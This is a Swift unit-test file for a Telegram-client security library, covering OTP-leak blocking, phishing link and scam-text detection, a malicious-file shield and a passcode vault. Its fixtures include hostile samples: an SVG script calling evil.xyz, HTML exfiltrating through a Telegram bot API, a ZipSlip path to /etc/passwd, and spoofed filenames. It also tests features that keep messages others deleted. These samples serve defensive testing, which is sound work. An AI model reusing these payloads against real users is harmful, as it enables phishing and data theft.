import XCTest
import CommonCrypto
@testable import SafegramCore

/// Mirrors the vault's PBKDF2 derivation, to build the UserDefaults entries older builds wrote.
private func legacyVaultHashHex(passcode: String, saltHex: String) -> String {
    let password = "safegram_ios_vault:\(passcode)"
    let salt = Array(saltHex.utf8)
    let derivedCount = 32
    var derived = [UInt8](repeating: 0, count: derivedCount)
    let status = CCKeyDerivationPBKDF(
        CCPBKDFAlgorithm(kCCPBKDF2),
        password,
        password.utf8.count,
        salt,
        salt.count,
        CCPseudoRandomAlgorithm(kCCPRFHmacAlgSHA256),
        65_536,
        &derived,
        derivedCount
    )
    XCTAssertTrue(status == kCCSuccess)
    return derived.map { String(format: "%02x", $0) }.joined()
}

final class SafegramCoreTests: XCTestCase {

    override func setUp() {
        super.setUp()
        SafegramLinkSecurity.shared.clearActiveOtpsForTesting()
    }

    func testUzcardAndHumoValidationAndBinLookup() {
        // Valid Luhn Humo card (Xalq Banki 986019)
        let validHumo = "9860 1901 1066 7697"
        XCTAssertTrue(SafegramBankManager.isValidBankCard(validHumo))
        let matches = SafegramBankManager.findCardMatches(in: "Menga shu kartaga tashlab bering: \(validHumo) rahmat")
        XCTAssertEqual(matches.count, 1)
        XCTAssertEqual(matches.first?.cardSystem, "HUMO")
        XCTAssertEqual(matches.first?.bankName, "Xalq Banki")

        // Reject zero-tail placeholder even if Luhn matches
        XCTAssertFalse(SafegramBankManager.isValidBankCard("8600 0000 0000 0006"))
        // Reject invalid Luhn typo
        XCTAssertFalse(SafegramBankManager.isValidBankCard("9860 1901 1066 7696"))
    }

    func testLoginCodeIsReadFromEveryTelegramLanguage() {
        let now = Date()
        let cases: [(String, String)] = [
            ("Login code: 41528. Do not give this code to anyone, even if they say they are from Telegram!", "41528"),
            ("Код для входа в Telegram: 41528. Не давайте код никому, даже если его требуют от имени Telegram!", "41528"),
            ("Telegram'ga kirish kodi: 41528. Bu kodni hech kimga bermang!", "41528"),
        ]
        for (text, expected) in cases {
            XCTAssertEqual(SafegramLinkSecurity.otpCodeRange(in: text).map { String(text[$0].filter { $0.isNumber }) }, expected, text)
            XCTAssertTrue(SafegramLinkSecurity.looksLikeTelegramOtpScreenshotText(text), text)
            let code = SafegramLinkSecurity.shared.inspectIncomingServiceMessage(
                peerId: 777000, text: text, messageDate: now.addingTimeInterval(-10), now: now
            )
            XCTAssertEqual(code, expected, text)
        }
        // No other digits may sit between the phrase and the code; text without a code gives nil.
        XCTAssertNil(SafegramLinkSecurity.otpCodeRange(in: "Код для входа в Telegram 2 раза: 41528"))
        XCTAssertNil(SafegramLinkSecurity.otpCodeRange(in: "Telegram: hech qanday raqam yo'q"))
        SafegramLinkSecurity.shared.clearActiveOtpsForTesting()
    }

    func testTelegram777000OtpProtectionBlocksLeakage() {
        let now = Date()
        let serviceMsg = "Login code: 58392. Do not give this code to anyone, even if they say they are from Telegram!"
        let code = SafegramLinkSecurity.shared.inspectIncomingServiceMessage(
            peerId: 777000,
            text: serviceMsg,
            messageDate: now.addingTimeInterval(-30),
            now: now
        )
        XCTAssertEqual(code, "58392")

        // Attempt to send plain or spaced/hyphenated OTP to a scam bot/person -> MUST BLOCK
        XCTAssertTrue(SafegramLinkSecurity.shared.shouldBlockOutgoingTextForOtpLeak(
            outgoingText: "Mana kod: 58-392",
            targetPeerId: 123456789,
            savedMessagesPeerId: 999999,
            now: now
        ))

        // Allowed in Saved Messages (self peer)
        XCTAssertFalse(SafegramLinkSecurity.shared.shouldBlockOutgoingTextForOtpLeak(
            outgoingText: "58392",
            targetPeerId: 999999,
            savedMessagesPeerId: 999999,
            now: now
        ))
    }

    func testIosFileShieldBlocksMobileconfigAndIgnoresApk() {
        // 1. iOS Configuration / MDM Profile (.mobileconfig) -> Strictly blocked on iOS
        let profileVerdict = SafegramFileShield.shared.inspectFile(
            fileName: "Free_Unlimited_VPN.mobileconfig",
            mimeType: "application/x-apple-aspen-config"
        )
        XCTAssertTrue(profileVerdict.isHazardous)
        XCTAssertTrue(profileVerdict.blockOpenOnIos)
        XCTAssertEqual(profileVerdict.kind, .iosConfigProfile)

        // 2. Android/Windows executables are out of scope on iOS: a plain .apk or .exe is not flagged
        let plainApkVerdict = SafegramFileShield.shared.inspectFile(
            fileName: "device-simulator.apk",
            mimeType: "application/vnd.android.package-archive"
        )
        XCTAssertFalse(plainApkVerdict.isHazardous)
        XCTAssertFalse(SafegramFileShield.shared.inspectFile(fileName: "setup.exe", mimeType: "application/x-msdownload").isHazardous)
        XCTAssertFalse(SafegramFileShield.shared.inspectFile(fileName: "photo.jpg.apk").isHazardous)
    }

    func testPhishingDomainAndBrandImpersonationDetection() {
        XCTAssertFalse(SafegramLinkSecurity.shared.inspectUrl("https://my.click.uz/clickp2p/1234").isDangerous)
        XCTAssertFalse(SafegramLinkSecurity.shared.inspectUrl("https://openbudget.uz/boards").isDangerous)

        XCTAssertTrue(SafegramLinkSecurity.shared.inspectUrl("https://openbudget-ovoz-bonus.xyz/login").isDangerous)
        XCTAssertTrue(SafegramLinkSecurity.shared.inspectUrl("https://uzumbank-aksiya.uz/card").isDangerous)
        XCTAssertTrue(SafegramLinkSecurity.shared.inspectUrl("http://185.220.101.44/auth").isDangerous)
    }

    func testPhotoScamDetectorMultilingualCategories() {
        let fakeFine = SafegramPhotoShield.analyzeRecognizedText(
            "IIV OGOHLANTIRISHI: Sizga 1 200 000 so'm jarima yozildi. 24 soat ichida to'lash uchun ilovani yuklab oling!"
        )
        XCTAssertTrue(fakeFine.isScam)
        XCTAssertEqual(fakeFine.category, .fakeGovFine)

        let fakePrize = SafegramPhotoShield.analyzeRecognizedText(
            "Tabriklaymiz! Siz 10 mln so'm yutuq egasi bo'ldingiz! Yutuqni olish uchun karta raqam va sms kod kiriting"
        )
        XCTAssertTrue(fakePrize.isScam)
        XCTAssertEqual(fakePrize.category, .fakePrize)

        let ordinaryReceipt = SafegramPhotoShield.analyzeRecognizedText(
            "Korzinka xarid cheki: Non 4 000 so'm, Sut 12 000 so'm. Xaridingiz uchun rahmat!"
        )
        XCTAssertFalse(ordinaryReceipt.isScam)
    }

    func testHiddenChatsVaultPasscodeHashing() {
        let ud = UserDefaults(suiteName: "org.safegram.tilav.test.\(UUID().uuidString)")!
        let vault = SafegramHiddenChatsManager(defaults: ud)
        XCTAssertFalse(vault.isPasscodeConfigured)
        vault.setupPasscode("2580")
        XCTAssertTrue(vault.isPasscodeConfigured)
        XCTAssertFalse(vault.verifyPasscode("0000"))
        XCTAssertTrue(vault.verifyPasscode("2580"))
    }

    func testRemoteBankConfigMappingAndSyncResponseDecoding() throws {
        let bankJson = """
        [
          {
            "id": "b1",
            "name": "Click Up",
            "packageName": "com.click.pay",
            "scheme": "clickuz://p2p?card={card}",
            "iosScheme": "clickup://",
            "iosUrlTemplate": "https://my.click.uz/clickp2p/{card}",
            "order": 1,
            "enabled": true
          },
          {
            "id": "b2",
            "name": "Disabled Bank",
            "scheme": "disabled://",
            "order": 2,
            "enabled": false
          }
        ]
        """
        let remoteBanks = try JSONDecoder().decode([SafegramRemoteBankConfig].self, from: Data(bankJson.utf8))
        let mapped = remoteBanks.compactMap { $0.toIosBankApp() }
        XCTAssertEqual(mapped.count, 1)
        XCTAssertEqual(mapped.first?.name, "Click Up")
        XCTAssertEqual(mapped.first?.urlSchemeCheck, "clickup://")
        XCTAssertEqual(mapped.first?.p2pUrlTemplate, "https://my.click.uz/clickp2p/{card}")

        let rulesJson = """
        {
          "modified": true,
          "version": "v42",
          "rules": [
            {
              "id": "r1",
              "sha256Hash": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
              "threatName": "Test Trojan",
              "severity": "HIGH",
              "action": "BLOCK_AND_DELETE",
              "enabled": true
            }
          ]
        }
        """
        let rulesResp = try JSONDecoder().decode(SafegramRulesResponse.self, from: Data(rulesJson.utf8))
        XCTAssertTrue(rulesResp.modified)
        XCTAssertEqual(rulesResp.version, "v42")
        XCTAssertEqual(rulesResp.rules.count, 1)

        SafegramFileShield.shared.applyRemoteRules(rulesResp.rules)
        let verdict = SafegramFileShield.shared.inspectFile(
            fileName: "doc.pdf",
            fullFileHashHex: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
        )
        XCTAssertTrue(verdict.isHazardous)
        XCTAssertEqual(verdict.kind, .blacklistedHash)
    }

    func testConfigForceReadDefaults() {
        let ud = UserDefaults(suiteName: "org.safegram.tilav.cfgtest.\(UUID().uuidString)")!
        let cfg = SafegramConfig(defaults: ud)
        XCTAssertTrue(cfg.isAutoMarkReadOnReplyEnabled)

        cfg.markPeerForceReadOnce(555001)
        XCTAssertTrue(cfg.consumeForceReadPeer(555001))
        XCTAssertFalse(cfg.consumeForceReadPeer(555001))
    }

    func testObfuscatedOtpVariantsAndNewLoginExclusion() {
        let now = Date()
        // New login alert must NOT be treated as an active OTP
        let newLogin = "New login. We detected a login into your account from device 58392."
        XCTAssertNil(SafegramLinkSecurity.shared.inspectIncomingServiceMessage(
            peerId: 777000,
            text: newLogin,
            messageDate: now.addingTimeInterval(-10),
            now: now
        ))

        // Record real 777000 login code
        let code = SafegramLinkSecurity.shared.inspectIncomingServiceMessage(
            peerId: 777000,
            text: "Login code: 56262. Do not give this code to anyone!",
            messageDate: now.addingTimeInterval(-15),
            now: now
        )
        XCTAssertEqual(code, "56262")

        // Reversed
        XCTAssertTrue(SafegramLinkSecurity.shared.matchesActiveOtp(in: "teskari: 26265", now: now))
        // Interleaved letters & emoji keycaps & zero-width spaces
        XCTAssertTrue(SafegramLinkSecurity.shared.matchesActiveOtp(in: "5a6b2c6d2", now: now))
        XCTAssertTrue(SafegramLinkSecurity.shared.matchesActiveOtp(in: "5️⃣6️⃣2️⃣6️⃣2️⃣", now: now))
        // Fullwidth digits
        XCTAssertTrue(SafegramLinkSecurity.shared.matchesActiveOtp(in: "５６２６２", now: now))
        // Spelled out in Uzbek, Russian, and English
        XCTAssertTrue(SafegramLinkSecurity.shared.matchesActiveOtp(in: "besh olti ikki olti ikki", now: now))
        XCTAssertTrue(SafegramLinkSecurity.shared.matchesActiveOtp(in: "пять шесть два шесть два", now: now))
        XCTAssertTrue(SafegramLinkSecurity.shared.matchesActiveOtp(in: "five six two six two", now: now))
        // Base64 encoded ("56262" -> "NTYyNjI=")
        XCTAssertTrue(SafegramLinkSecurity.shared.matchesActiveOtp(in: "token=NTYyNjI=", now: now))
    }

    func testSpoofedLinksShortenersAndMaliciousDocuments() {
        // Spoofed display URL
        let spoof = SafegramLinkSecurity.shared.inspectDisplayedUrl(
            displayText: "https://my.gov.uz/check",
            actualUrl: "https://my-gov-verify.com/steal"
        )
        XCTAssertTrue(spoof.isDangerous)
        XCTAssertEqual(spoof.reasonCode, "SPOOFED_DISPLAY_URL")

        // `@` userinfo deception
        let atSpoof = SafegramLinkSecurity.shared.inspectUrl("https://telegram.org@evil-site.com/auth")
        XCTAssertTrue(atSpoof.isDangerous)
        XCTAssertEqual(atSpoof.reasonCode, "USERINFO_AT_SPOOF")

        // Plain email addresses (e.g. inside 777000 login screenshot) must NOT trigger phishing false positive
        let plainEmail = SafegramLinkSecurity.shared.inspectUrl("sh*************0@gmail.com")
        XCTAssertFalse(plainEmail.isDangerous)
        let mailtoEmail = SafegramLinkSecurity.shared.inspectUrl("mailto:user@gmail.com")
        XCTAssertFalse(mailtoEmail.isDangerous)
        let otpShotText = "Login code: 97183. Do not give this code to anyone, even if they say they are from Telegram! This code was also sent to your email sh*************0@gmail.com."
        XCTAssertFalse(SafegramPhotoShield.analyzeRecognizedText(otpShotText).isScam)
        XCTAssertTrue(SafegramLinkSecurity.looksLikeTelegramOtpScreenshotText(otpShotText))

        // Shortener detection
        XCTAssertTrue(SafegramLinkSecurity.shared.isShortenerUrl("https://bit.ly/3xyz"))
        XCTAssertFalse(SafegramLinkSecurity.shared.isShortenerUrl("https://safegram.uz"))

        // Unicode RTL spoofing & double extension
        let rtlVerdict = SafegramFileShield.shared.inspectFile(fileName: "photo_\u{202E}gpj.ipa")
        XCTAssertTrue(rtlVerdict.isHazardous)
        XCTAssertEqual(rtlVerdict.kind, .maliciousDocument)

        let doubleExt = SafegramFileShield.shared.inspectFile(fileName: "Jarima_IIV.pdf.mobileconfig")
        XCTAssertTrue(doubleExt.isHazardous)
        XCTAssertEqual(doubleExt.kind, .maliciousDocument)

        // PDF with /JavaScript
        let badPdf = SafegramFileShield.shared.inspectFile(
            fileName: "invoice.pdf",
            mimeType: "application/pdf",
            fileDataPrefix: Data("%PDF-1.7\n1 0 obj << /JavaScript (alert(1)) >> endobj".utf8)
        )
        XCTAssertTrue(badPdf.isHazardous)
        XCTAssertEqual(badPdf.kind, .maliciousDocument)

        // SVG with <script>
        let badSvg = SafegramFileShield.shared.inspectFile(
            fileName: "banner.svg",
            mimeType: "image/svg+xml",
            fileDataPrefix: Data("<svg><script>fetch('https://evil.xyz')</script></svg>".utf8)
        )
        XCTAssertTrue(badSvg.isHazardous)
        XCTAssertEqual(badSvg.kind, .maliciousDocument)

        // HTML Telegram bot exfiltration
        let badHtml = SafegramFileShield.shared.inspectFile(
            fileName: "prize.html",
            mimeType: "text/html",
            fileDataPrefix: Data("<script>fetch('https://api.telegram.org/bot123:abc/sendMessage')</script>".utf8)
        )
        XCTAssertTrue(badHtml.isHazardous)
        XCTAssertEqual(badHtml.kind, .maliciousDocument)

        // ZIP ZipSlip traversal
        var zipSlip = Data([0x50, 0x4B, 0x03, 0x04])
        zipSlip.append(Data("../../etc/passwd".utf8))
        let badZip = SafegramFileShield.shared.inspectFile(
            fileName: "docs.zip",
            mimeType: "application/zip",
            fileDataPrefix: zipSlip
        )
        XCTAssertTrue(badZip.isHazardous)
        XCTAssertEqual(badZip.kind, .maliciousDocument)
    }

    func testPaymentCoercionHeuristics() {
        XCTAssertTrue(SafegramBankManager.isPaymentRequestSuspicious(in: "Shoshilinch kasalxonadaman, ertaga qaytaraman qarz berib tur"))
        XCTAssertTrue(SafegramBankManager.isPaymentRequestSuspicious(in: "Срочно одолжи денег, авария!"))
        XCTAssertFalse(SafegramBankManager.isPaymentRequestSuspicious(in: "Salom, tushlik uchun rahmat"))
    }

    func testHiddenVaultDecoyPasscodeLockoutAndHistoryPersistence() {
        let suite = "org.safegram.tilav.vaulttest.\(UUID().uuidString)"
        let ud = UserDefaults(suiteName: suite)!
        let vault = SafegramHiddenChatsManager(defaults: ud, keychainService: suite)

        vault.setupPasscode("2580")
        XCTAssertFalse(vault.setupDecoyPasscode("2580")) // Decoy must differ from real
        XCTAssertTrue(vault.setupDecoyPasscode("0000"))

        vault.lockVault()
        XCTAssertEqual(vault.vaultState, .locked)
        XCTAssertEqual(vault.evaluatePasscode("0000"), .unlockedDecoy)
        XCTAssertTrue(vault.isDecoyModeActive)

        vault.lockVault()
        XCTAssertEqual(vault.evaluatePasscode("2580"), .unlockedReal)
        XCTAssertFalse(vault.isDecoyModeActive)

        // 5 consecutive wrong attempts trigger 30s lockout
        let t0 = Date()
        for _ in 0..<5 {
            XCTAssertEqual(vault.evaluatePasscode("9999", now: t0), .locked)
        }
        XCTAssertGreaterThan(vault.remainingLockoutSeconds(now: t0.addingTimeInterval(5)), 20)
        // Even real passcode is blocked during lockout
        XCTAssertEqual(vault.evaluatePasscode("2580", now: t0.addingTimeInterval(5)), .locked)
        // Unlocks after 30s
        XCTAssertEqual(vault.evaluatePasscode("2580", now: t0.addingTimeInterval(35)), .unlockedReal)

        // Protected peers cannot be hidden
        XCTAssertFalse(vault.canHidePeer(peerRawId: 777000, selfRawId: 111))
        XCTAssertFalse(vault.canHidePeer(peerRawId: 888000, selfRawId: 111))
        XCTAssertFalse(vault.canHidePeer(peerRawId: 111, selfRawId: 111))
        XCTAssertTrue(vault.canHidePeer(peerRawId: 222, selfRawId: 111))

        // History manager user-delete tracking
        let hist = SafegramHistoryManager(defaults: ud)
        hist.markUserDeleted(peerId: 1001, messageId: 77)
        XCTAssertTrue(hist.isUserDeleted(peerId: 1001, messageId: 77))
        hist.removeUserDeleted(peerId: 1001, messageId: 77)
        XCTAssertFalse(hist.isUserDeleted(peerId: 1001, messageId: 77))
    }

    func testHistoryManagerUserDeletionsPersistPerAccountWithTtl() {
        let ud = UserDefaults(suiteName: "org.safegram.tilav.histtest.\(UUID().uuidString)")!
        var now: TimeInterval = 1_000_000
        let hist = SafegramHistoryManager(defaults: ud, currentTime: { now })
        hist.markUserDeleted(accountId: 5, peerId: 1001, messageId: 77)
        XCTAssertTrue(hist.isUserDeleted(accountId: 5, peerId: 1001, messageId: 77))
        XCTAssertFalse(hist.isUserDeleted(accountId: 6, peerId: 1001, messageId: 77))

        // Survives a restart within the TTL.
        now += 60
        let restarted = SafegramHistoryManager(defaults: ud, currentTime: { now })
        XCTAssertTrue(restarted.isUserDeleted(accountId: 5, peerId: 1001, messageId: 77))

        // Forgotten after the TTL, also after a restart.
        now += SafegramHistoryManager.userDeletedTtl
        XCTAssertFalse(restarted.isUserDeleted(accountId: 5, peerId: 1001, messageId: 77))
        let later = SafegramHistoryManager(defaults: ud, currentTime: { now })
        XCTAssertFalse(later.isUserDeleted(accountId: 5, peerId: 1001, messageId: 77))
    }

    func testHistoryManagerReadsLegacyKeysAndListsAccountMarkers() {
        let ud = UserDefaults(suiteName: "org.safegram.tilav.histtest.\(UUID().uuidString)")!
        ud.set(["1001_77", "a5_1002_8", "a6_1003_9"], forKey: "safegram_history_deleted_keys")
        let legacyEdits: [String: [SafegramEditedVersion]] = ["1001_77": [SafegramEditedVersion(text: "old", editedAtUnix: 10)]]
        ud.set(try? JSONEncoder().encode(legacyEdits), forKey: "safegram_history_edits_json")
        let hist = SafegramHistoryManager(defaults: ud)

        XCTAssertTrue(hist.isMessagePreservedAfterDelete(accountId: 5, peerId: 1001, messageId: 77))
        XCTAssertTrue(hist.isMessagePreservedAfterDelete(accountId: 5, peerId: 1002, messageId: 8))
        XCTAssertFalse(hist.isMessagePreservedAfterDelete(accountId: 5, peerId: 1003, messageId: 9))
        XCTAssertEqual(hist.preservedDeletedMessages(accountId: 5), [SafegramPreservedMessageRef(peerId: 1002, messageId: 8)])
        XCTAssertEqual(hist.getEditHistory(accountId: 5, peerId: 1001, messageId: 77).map(\.text), ["old"])

        hist.removePreservedDeletedMarkers(accountId: 5, messages: [SafegramPreservedMessageRef(peerId: 1002, messageId: 8)])
        XCTAssertFalse(hist.isMessagePreservedAfterDelete(accountId: 5, peerId: 1002, messageId: 8))
        XCTAssertEqual(hist.preservedDeletedCount, 2)
        hist.clearPreservedDeletedMarkers()
        XCTAssertEqual(hist.preservedDeletedCount, 0)
        XCTAssertFalse(SafegramHistoryManager(defaults: ud).isMessagePreservedAfterDelete(accountId: 5, peerId: 1001, messageId: 77))
    }

    func testHistoryManagerSeesMarkersWrittenByAnotherProcess() {
        // Two managers over one store stand for the app and the notification service extension.
        let ud = UserDefaults(suiteName: "org.safegram.tilav.histtest.\(UUID().uuidString)")!
        let app = SafegramHistoryManager(defaults: ud)
        let wasAntiDelete = SafegramConfig.shared.isAntiDeleteEnabled
        let wasEditHistory = SafegramConfig.shared.isEditHistoryEnabled
        SafegramConfig.shared.isAntiDeleteEnabled = true
        SafegramConfig.shared.isEditHistoryEnabled = true
        defer {
            SafegramConfig.shared.isAntiDeleteEnabled = wasAntiDelete
            SafegramConfig.shared.isEditHistoryEnabled = wasEditHistory
        }
        app.recordOriginalBeforeEdit(accountId: 5, peerId: 1001, messageId: 77, previousText: "first", timestamp: 10)
        XCTAssertFalse(app.isMessagePreservedAfterDelete(accountId: 5, peerId: 1001, messageId: 77))

        let fileExtension = SafegramHistoryManager(defaults: ud)
        fileExtension.markMessageDeletedLocally(accountId: 5, peerId: 1001, messageId: 77)

        // The app sees the extension's marker, and the edit history it wrote before is still there.
        XCTAssertTrue(app.isMessagePreservedAfterDelete(accountId: 5, peerId: 1001, messageId: 77))
        XCTAssertEqual(app.getEditHistory(accountId: 5, peerId: 1001, messageId: 77).map(\.text), ["first"])

        // A later write by the app keeps the extension's marker.
        app.markMessageDeletedLocally(accountId: 5, peerId: 1001, messageId: 78)
        XCTAssertTrue(SafegramHistoryManager(defaults: ud).isMessagePreservedAfterDelete(accountId: 5, peerId: 1001, messageId: 77))
        XCTAssertTrue(fileExtension.isMessagePreservedAfterDelete(accountId: 5, peerId: 1001, messageId: 78))
    }

    func testPhotoLensEntitiesAndSmartBlurPiiDetection() {
        let lines = [
            "Karta: 9860 1901 1066 7697",
            "Telefon: +998 90 123 45 67",
            "Aloqa: @tilav_channel va info@safegram.uz",
            "Sayt: https://safegram.uz va https://openbudget-ovoz.xyz/win"
        ]
        let entities = SafegramLensEntityExtractor.extractEntities(from: lines)
        XCTAssertTrue(entities.contains { $0.kind == .bankCard && $0.normalizedValue == "9860190110667697" })
        XCTAssertTrue(entities.contains { $0.kind == .phone && $0.normalizedValue == "+998901234567" })
        XCTAssertTrue(entities.contains { $0.kind == .username && $0.normalizedValue == "tilav_channel" })
        XCTAssertTrue(entities.contains { $0.kind == .email && $0.normalizedValue == "info@safegram.uz" })
        XCTAssertTrue(entities.contains { $0.kind == .url && $0.isDangerous })

        let box = CGRect(x: 0.1, y: 0.2, width: 0.5, height: 0.05)
        let regions: [SafegramRecognizedRegion] = [
            SafegramRecognizedRegion(text: "Pasport: AA1234567", normalizedBoundingBox: box, isSensitiveCardOrOtp: false),
            SafegramRecognizedRegion(text: "JSHSHIR: 31504991234567", normalizedBoundingBox: box, isSensitiveCardOrOtp: false),
            SafegramRecognizedRegion(text: "Hisob: 20208000100123456789", normalizedBoundingBox: box, isSensitiveCardOrOtp: false),
            SafegramRecognizedRegion(text: "CVV: 482", normalizedBoundingBox: box, isSensitiveCardOrOtp: false),
            SafegramRecognizedRegion(text: "IFUT: 62010 OKED: 12345678901234", normalizedBoundingBox: box, isSensitiveCardOrOtp: false)
        ]
        let sensitive = SafegramLensEntityExtractor.extractSensitiveRegions(from: regions, activeOtps: [])
        XCTAssertTrue(sensitive.contains { $0.kind == .uzPassport && $0.matchedText == "AA1234567" })
        XCTAssertTrue(sensitive.contains { $0.kind == .pinflJshshir14 && $0.matchedText == "31504991234567" })
        XCTAssertTrue(sensitive.contains { $0.kind == .uzBankAccount20 && $0.matchedText == "20208000100123456789" })
        XCTAssertTrue(sensitive.contains { $0.kind == .cvvCvc && $0.matchedText == "482" })
        // Public tax codes (IFUT / OKED) must NOT be flagged as PINFL or OTP
        XCTAssertFalse(sensitive.contains { $0.matchedText == "62010" || $0.matchedText == "12345678901234" })
    }

    func testVaultMigratesLegacyUserDefaultsSecretsAndNeverWritesNewOnes() {
        let suite = "org.safegram.tilav.vaultmigration.\(UUID().uuidString)"
        let ud = UserDefaults(suiteName: suite)!
        let legacySalt = "00112233445566778899aabbccddeeff"
        ud.set(legacySalt, forKey: "safegram_vault_salt")
        ud.set(legacyVaultHashHex(passcode: "1357", saltHex: legacySalt), forKey: "safegram_vault_hash")

        // useKeychain: false -> the in-memory secure store stands in for the Keychain on the host.
        let vault = SafegramHiddenChatsManager(defaults: ud, keychainService: suite, useKeychain: false)
        XCTAssertTrue(vault.isPasscodeConfigured)
        // Migrated into secure storage, so the plaintext-store copies are gone.
        XCTAssertNil(ud.object(forKey: "safegram_vault_salt"))
        XCTAssertNil(ud.object(forKey: "safegram_vault_hash"))
        XCTAssertTrue(vault.verifyPasscode("1357"))
        vault.lockVault()
        XCTAssertFalse(vault.verifyPasscode("2468"))

        // New secrets are never written to UserDefaults.
        XCTAssertTrue(vault.setupPasscode("8642"))
        XCTAssertNil(ud.object(forKey: "safegram_vault_salt"))
        XCTAssertNil(ud.object(forKey: "safegram_vault_hash"))
        XCTAssertTrue(vault.setupDecoyPasscode("9753"))
        XCTAssertNil(ud.object(forKey: "safegram_decoy_salt"))
        XCTAssertNil(ud.object(forKey: "safegram_decoy_hash"))

        vault.lockVault()
        XCTAssertEqual(vault.evaluatePasscode("1357"), .locked)
        XCTAssertEqual(vault.evaluatePasscode("8642"), .unlockedReal)
        vault.lockVault()
        XCTAssertEqual(vault.evaluatePasscode("9753"), .unlockedDecoy)

        vault.clearDecoyPasscode()
        XCTAssertFalse(vault.isDecoyPasscodeConfigured)
        XCTAssertTrue(vault.isPasscodeConfigured)
    }

    func testLinkSecurityUrlClassification() {
        let link = SafegramLinkSecurity.shared

        // Official domains and non-web schemes stay safe
        XCTAssertFalse(link.inspectUrl("https://checkout.paycom.uz/abc").isDangerous)
        XCTAssertFalse(link.inspectUrl("https://www.kapitalbank.uz/").isDangerous)
        XCTAssertFalse(link.inspectUrl("https://t.me/durov").isDangerous)
        XCTAssertFalse(link.inspectUrl("https://example.com/about").isDangerous)
        XCTAssertFalse(link.inspectUrl("tel:+998901234567").isDangerous)
        XCTAssertFalse(link.inspectUrl("").isDangerous)

        let apkDownload = link.inspectUrl("https://files.example.com/app.apk")
        XCTAssertTrue(apkDownload.isDangerous)
        XCTAssertEqual(apkDownload.reasonCode, "MALWARE_DOWNLOAD_URL")

        XCTAssertEqual(link.inspectUrl("https://cdn.example.com/vpn.mobileconfig").reasonCode, "MALWARE_DOWNLOAD_URL")
        XCTAssertEqual(link.inspectUrl("http://185.220.101.44/auth").reasonCode, "RAW_IP_HOST")
        XCTAssertEqual(link.inspectUrl("https://xn--clck-epa.uz/").reasonCode, "IDN_HOMOGRAPH")
        XCTAssertEqual(link.inspectUrl("https://payme-bonus.uz/").reasonCode, "BRAND_PHISHING_PAYME")
        // Digit homoglyph ("1" -> "l") still matches the protected brand
        XCTAssertEqual(link.inspectUrl("https://c1ick.uz/pay").reasonCode, "BRAND_PHISHING_CLICK")

        let tldBait = link.inspectUrl("https://free-bonus.xyz/")
        XCTAssertTrue(tldBait.isDangerous)
        XCTAssertFalse(tldBait.isHighRisk)
        XCTAssertEqual(tldBait.reasonCode, "SUSPICIOUS_TLD_BAIT")

        XCTAssertTrue(link.isShortenerUrl("https://www.tinyurl.com/abc"))
        XCTAssertFalse(link.isShortenerUrl("https://example.com/abc"))
    }

    func testFileShieldMagicByteDetection() {
        let shield = SafegramFileShield.shared
        let cfg = SafegramConfig.shared
        let previousMagic = cfg.isMagicBytesScanEnabled
        defer {
            cfg.isMagicBytesScanEnabled = previousMagic
        }
        cfg.isMagicBytesScanEnabled = true

        // An Android package renamed to ".jpg", a Windows PE ("MZ") or a raw DEX header is not flagged on iOS
        var apkAsJpg = Data([0x50, 0x4B, 0x03, 0x04])
        apkAsJpg.append(Data("AndroidManifest.xml".utf8))
        XCTAssertFalse(shield.inspectFile(fileName: "photo.jpg", mimeType: "image/jpeg", fileDataPrefix: apkAsJpg).isHazardous)
        var peData = Data([0x4D, 0x5A, 0x90, 0x00])
        peData.append(Data(repeating: 0, count: 60))
        XCTAssertFalse(shield.inspectFile(fileName: "scan_result.bin", fileDataPrefix: peData).isHazardous)
        let dexData = Data([0x64, 0x65, 0x78, 0x0A, 0x30, 0x33, 0x35, 0x00])
        XCTAssertFalse(shield.inspectFile(fileName: "data.bin", fileDataPrefix: dexData).isHazardous)

        // An iOS configuration profile is caught by its plist payload, whatever its name
        let profilePlist = Data("<?xml version=\"1.0\"?><plist><dict><key>PayloadContent</key><array/><key>PayloadType</key><string>Configuration</string></dict></plist>".utf8)
        let profileVerdict = shield.inspectFile(fileName: "document.txt", fileDataPrefix: profilePlist)
        XCTAssertTrue(profileVerdict.isHazardous)
        XCTAssertEqual(profileVerdict.kind, .iosConfigProfile)

        // A ZIP holding an iOS app bundle is a sideload package, whatever its name
        var ipaZip = Data([0x50, 0x4B, 0x03, 0x04])
        ipaZip.append(Data("Payload/Evil.app/Info.plist".utf8))
        let ipaVerdict = shield.inspectFile(fileName: "photos.zip", mimeType: "application/zip", fileDataPrefix: ipaZip)
        XCTAssertTrue(ipaVerdict.isHazardous)
        XCTAssertEqual(ipaVerdict.kind, .iosSideloadPackage)
        XCTAssertTrue(ipaVerdict.blockOpenOnIos)

        // An ordinary ZIP is clean
        var plainZip = Data([0x50, 0x4B, 0x03, 0x04])
        plainZip.append(Data("readme.txt".utf8))
        XCTAssertFalse(shield.inspectFile(fileName: "archive.zip", mimeType: "application/zip", fileDataPrefix: plainZip).isHazardous)
    }

    func testLensExtractorCardsAndPhones() {
        let entities = SafegramLensEntityExtractor.extractEntities(from: [
            "Karta: 9860 1901 1066 7697",
            "Xato karta: 9860 1901 1066 7696",
            "Tel: 93 123 45 67"
        ])
        let cards = entities.filter { $0.kind == .bankCard }
        // Only the Luhn-valid card is extracted
        XCTAssertEqual(cards.map { $0.normalizedValue }, ["9860190110667697"])
        XCTAssertEqual(cards.first?.rawText, "9860 1901 1066 7697")
        XCTAssertEqual(cards.first?.cardSystem, "HUMO")
        // A 9-digit local number is normalised with the +998 country code
        XCTAssertTrue(entities.contains { $0.kind == .phone && $0.normalizedValue == "+998931234567" })
    }

    func testConfigAppStoreGatingAndDefaults() {
        let cfg = SafegramConfig(defaults: UserDefaults(suiteName: UUID().uuidString)!)
        let allowed = SafegramConfig.stealthFeaturesAvailable

        // Registered defaults
        XCTAssertFalse(cfg.isAntiDeleteEnabled)
        XCTAssertFalse(cfg.isEditHistoryEnabled)
        XCTAssertFalse(cfg.isSaveViewOnceEnabled)
        XCTAssertFalse(cfg.isGhostModeEnabled)
        XCTAssertTrue(cfg.isOtpProtectionEnabled)
        XCTAssertTrue(cfg.isMagicBytesScanEnabled)

        // Gated getters follow the compile-time App Store flag
        cfg.isAntiDeleteEnabled = true
        cfg.isEditHistoryEnabled = true
        cfg.isSaveViewOnceEnabled = true
        cfg.isGhostModeEnabled = true
